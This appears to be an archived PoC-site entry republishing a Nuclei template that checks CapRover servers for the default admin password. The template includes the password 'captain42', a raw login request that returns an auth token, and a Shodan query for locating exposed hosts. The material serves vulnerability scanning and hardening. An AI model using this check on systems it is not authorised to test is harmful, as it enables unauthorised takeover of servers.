---
title: 'caprover-default-login: Caprover - Default Login'
cve: ''
severity: 高危
type: ''
vendor: ''
product: Caprover
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/caprover/caprover-default-login.yaml
biupoc_url: https://poc.biu.life/ti/LRrkwBRO5bolD5suj0WydrzuG85PcdK4xjjxV7jMkfWMaoSK2-0Jy7HGtt4UQQctVnOyqkav9pq88FKt
references:
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/caprover/caprover-default-login.yaml
- https://pentest-tools.com/vulnerabilities-exploits/caprover-default-login_24307
- https://caprover.com/docs/get-started.html
- https://caprover.com/docs/best-practices.html
- https://github.com/caprover/caprover/issues/408
- https://caprover.com/docs/troubleshooting.html
- https://caprover.com/docs/run-locally.html
- https://github.com/caprover/caprover/issues/277
---

# caprover-default-login: Caprover - Default Login

> 数据来源：[BiuPoC](https://poc.biu.life/ti/LRrkwBRO5bolD5suj0WydrzuG85PcdK4xjjxV7jMkfWMaoSK2-0Jy7HGtt4UQQctVnOyqkav9pq88FKt) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Caprover
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Caprover defaultl login has been detected.

## PoC

```yaml
id: caprover-default-login

info:
  name: Caprover - Default Login
  author: ritikchaddha
  severity: high
  description: |
    Caprover defaultl login has been detected.
  metadata:
    verified: true
    max-request: 1
    shodan-query: http.favicon.hash:988422585
  tags: caprover,default-login,misconfig,vuln

variables:
  password: captain42

http:
  - raw:
      - |
        POST /api/v2/login HTTP/1.1
        Host: {{Hostname}}
        Content-Type: application/json
        x-namespace: captain

        {"password":"{{password}}"}

    matchers:
      - type: dsl
        dsl:
          - 'contains_all(body, "status\":100", "Login succeeded", "token\":")'
          - 'contains(header, "application/json")'
          - 'status_code == 200'
        condition: and
# digest: 490a00463044022000fe24ef30d5492834f292a86dfdcafe5b2983a8937c6b9a853ee8cd775d152f0220119fb7c6ff85db1e7cc49d52c3dbf97380019c93e6546c4af09eb815bf9eb72c:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_caprover-default-login-caprover-default-login.yaml`](../../pocs/2025/2025_caprover-default-login-caprover-default-login.yaml)


## 参考链接

- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/caprover/caprover-default-login.yaml
- https://pentest-tools.com/vulnerabilities-exploits/caprover-default-login_24307
- https://caprover.com/docs/get-started.html
- https://caprover.com/docs/best-practices.html
- https://github.com/caprover/caprover/issues/408
- https://caprover.com/docs/troubleshooting.html
- https://caprover.com/docs/run-locally.html
- https://github.com/caprover/caprover/issues/277
